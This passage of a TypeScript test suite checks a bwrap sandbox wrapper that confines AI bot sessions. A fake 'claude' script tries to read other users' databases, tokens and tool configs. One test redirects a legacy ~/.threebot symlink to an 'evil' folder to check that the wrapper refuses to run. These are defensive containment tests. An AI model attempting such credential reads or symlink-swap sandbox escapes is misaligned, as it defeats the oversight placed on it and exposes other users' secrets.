    const plan = isolationPlan(l.paths);
    // The fake `claude` says it is ready, waits for the host to change T3's files, then reads everything and writes where it may.
    const ready = path.join(l.botDir, "ready");
    const go = path.join(l.botDir, "go");
    const made = {
      attachment: path.join(userdata, "attachments", "from-bot.txt"),
      transcript: path.join(own, "new.jsonl"),
    };
    writeFileSync(
      l.fake,
      `#!/bin/sh
: > "${ready}"; i=0; while [ ! -e "${go}" ] && [ $i -lt 200 ]; do sleep 0.05; i=$((i+1)); done
for f in "$@"; do printf '%s=%s\\n' "$f" "$(cat "$f" 2>/dev/null)"; done
for f in "${made.attachment}" "${made.transcript}"; do if echo made > "$f" 2>/dev/null; then echo "$f=wrote"; fi; done
`,
    );
    chmodSync(l.fake, 0o755);
    const wrapper = installWrapper({
      binDir: path.join(l.paths.kinbotHome, "bin"),
      script: renderWrapper({ bwrap: (bwrap as { bwrap: string }).bwrap, claude: l.fake, plan }),
    });
    writeFileSync(plan.botUserSettings, "{}");
    const session = async (cwd: string, race: boolean) => {
      rmSync(ready, { force: true });
      rmSync(go, { force: true });
      const child = spawn(wrapper, Object.values(files), { cwd, env: { PATH: process.env.PATH!, HOME: l.paths.home } });
      let out = "";
      let err = "";
      child.stdout.setEncoding("utf8").on("data", (chunk: string) => (out += chunk));
      child.stderr.setEncoding("utf8").on("data", (chunk: string) => (err += chunk));
      const closed = new Promise<number | null>((resolve) => child.on("close", resolve));
      for (let i = 0; i < 200 && !existsSync(ready); i++) await new Promise((resolve) => setTimeout(resolve, 25));
      if (race) {
        // What SQLite does while the session runs: a journal made, the WAL made again, a new database renamed over the old.
        writeFileSync(files.journal, "journal: Bearer made-later");
        rmSync(files.wal);
        writeFileSync(files.wal, "wal: Bearer made-later");
        writeFileSync(`${files.db}.new`, "db: Bearer renamed-in");
        renameSync(`${files.db}.new`, files.db);
        writeFileSync(path.join(userdata, "providers", "made-later.json"), "Bearer made-later");
      }
      writeFileSync(go, "");
      assert.equal(await closed, 0, err);
      return out;
    };
    const seen = await session(l.botDir, true);
    for (const name of ["db", "wal", "journal", "log", "provider", "capture", "codex", "other"] as const)
      assert.ok(seen.includes(`${files[name]}=\n`), `${name} reads as empty in a bot's session: ${seen}`);
    assert.ok(!seen.includes("Bearer"), `no token of anyone's in a bot's session: ${seen}`);
    // What the bot's session needs stays: its own transcript, the attachments (written too) and the files the user gave it.
    assert.ok(seen.includes(`${files.ownTranscript}=ownTranscript:`), "its own transcript is there");
    for (const name of ["attachment", "secretFile"] as const)
      assert.ok(seen.includes(`${files[name]}=${name}:`), `${name} is there`);
    for (const file of Object.values(made)) {
      assert.ok(seen.includes(`${file}=wrote`), `${file} written`);
      assert.equal(readFileSync(file, "utf8"), "made\n", "and it reaches the host");
    }
    // The owner's own session keeps all of it.
    const owner = path.join(l.root, "own-project");
    mkdirSync(owner);
    const theirs = await session(owner, false);
    for (const name of ["db", "journal", "provider", "codex", "other"] as const)
      assert.ok(
        theirs.includes(`${files[name]}=`) && !theirs.includes(`${files[name]}=\n`),
        `${name} in the owner's session`,
      );
    // Claude's own sandbox and Read rules name them too, privacy option or not.
    const hardening = JSON.stringify(
      applyClaudeHardening({}, { plan, botDir: l.botDir, guard: "guard", privacy: false }),
    );
    for (const rule of [
      `Read(${ruleAbsolute(files.db)})`,
      `Read(${ruleAbsolute(path.join(userdata, "providers"))}/**)`,
      `Read(${ruleAbsolute(path.join(l.paths.home, ".codex"))}/**)`,
    ])
      assert.ok(hardening.includes(rule), rule);
  },
);

// fork (rename): after `~/.threebot` moved to `~/.kinbot`, T3's projects, Claude's transcripts and a git worktree's `.git` file still
// name the bots by the old path, which is a link now. A session started through it is a bot's all the same (the wrapper compares real
// paths), and the link can't be made to name another folder: that session would not be taken for a bot's.
test(
  "isolation after the move: a session reached through ~/.threebot is a bot's, and a link that names anything else stops the wrapper",
  needsBwrap,
  async (t) => {
    const l = layout(t);
    const legacy = path.join(l.paths.home, ".threebot");
    symlinkSync(".kinbot", legacy);
    const beta = path.join(l.paths.botsRoot, "beta");
    for (const [bot, name] of [
      [l.botDir, "alpha"],
      [beta, "beta"],
    ] as const) {
      git(path.dirname(bot), "init", "-q", "-b", "main", bot);
      git(bot, "commit", "-q", "--allow-empty", "-m", "first");
      writeFileSync(path.join(bot, ".mcp.json"), `${name}-token`);
    }
    // T3 made the worktree through the project path it was given, the old one: its `.git` file names a gitdir under ~/.threebot.
    const worktree = path.join(l.paths.home, ".t3", "worktrees", "alpha-wt");
    git(l.botDir, "worktree", "add", "-q", worktree, "-b", "wt");
    const gitdir = readFileSync(path.join(worktree, ".git"), "utf8").trim().replace("gitdir: ", "");
    assert.ok(gitdir.startsWith(l.paths.botsRoot));
    const throughLink = gitdir.replace(l.paths.kinbotHome, legacy);
    writeFileSync(path.join(worktree, ".git"), `gitdir: ${throughLink}\n`);
    const plan = isolationPlan({ ...l.paths, legacyHomeLink: legacy });
    assert.deepEqual(plan.legacyHomeLinks, [{ link: legacy, target: l.paths.kinbotHome }]);
    writeFileSync(
      l.fake,
      `#!/bin/sh\nfor f in "$@"; do printf '%s=%s\\n' "$f" "$(cat "$f" 2>/dev/null | head -c 40)"; done\nprintf 'cwd=%s\\n' "$(pwd -P)"\n`,
    );
    chmodSync(l.fake, 0o755);
    const wrapper = installWrapper({
      binDir: path.join(l.paths.kinbotHome, "bin"),
      script: renderWrapper({ bwrap: (bwrap as { bwrap: string }).bwrap, claude: l.fake, plan }),
    });
    const session = (cwd: string) =>
      spawnSync(wrapper, [path.join(beta, ".mcp.json"), path.join(l.botDir, ".mcp.json")], {
        cwd,
        env: { PATH: process.env.PATH!, HOME: l.paths.home },
        encoding: "utf8",
      });
    // The same two sessions, by the real path and by the old one: the other bot's tool config reads as empty, its own stays.
    for (const cwd of [l.botDir, path.join(legacy, "bots", "alpha"), worktree]) {
      const result = session(cwd);
      assert.equal(result.status, 0, result.stderr);
      assert.ok(
        result.stdout.includes(`${path.join(beta, ".mcp.json")}=\n`),
        `beta's .mcp.json reads as empty (${cwd}): ${result.stdout}`,
      );
      assert.ok(result.stdout.includes(`${path.join(l.botDir, ".mcp.json")}=alpha-token`), `its own stays (${cwd})`);
    }
    assert.match(
      session(path.join(legacy, "bots", "alpha")).stdout,
      new RegExp(`cwd=${l.botDir}$`, "m"),
      "the session runs in the real folder",
    );

    // A bot (or anything else) that makes ~/.threebot name another folder stops every session instead of getting an unrestricted one.
    const evil = path.join(l.root, "evil");
    mkdirSync(path.join(evil, "bots", "alpha"), { recursive: true });
    rmSync(legacy);
    symlinkSync(evil, legacy);
    const swapped = session(path.join(legacy, "bots", "alpha"));
    assert.equal(swapped.status, 126);
    assert.match(swapped.stderr, /\.threebot should be a link to .*\.kinbot and is not/);
    rmSync(legacy);
    mkdirSync(path.join(legacy, "bots", "alpha"), { recursive: true }); // a real folder where the link was
    assert.equal(session(path.join(legacy, "bots", "alpha")).status, 126);
    // Gone altogether: nothing resolves through it, and nothing is refused for it.
    rmSync(legacy, { recursive: true });
    assert.equal(session(l.botDir).status, 0);
  },
);

test("a plan without the old-path link leaves the wrapper as it was", (t) => {
  const l = layout(t);
  const plan = isolationPlan(l.paths);
  assert.deepEqual(plan.legacyHomeLinks, []);
  assert.doesNotMatch(renderWrapper({ bwrap: "/usr/bin/bwrap", claude: "/bin/claude", plan }), /should be a link to/);
});
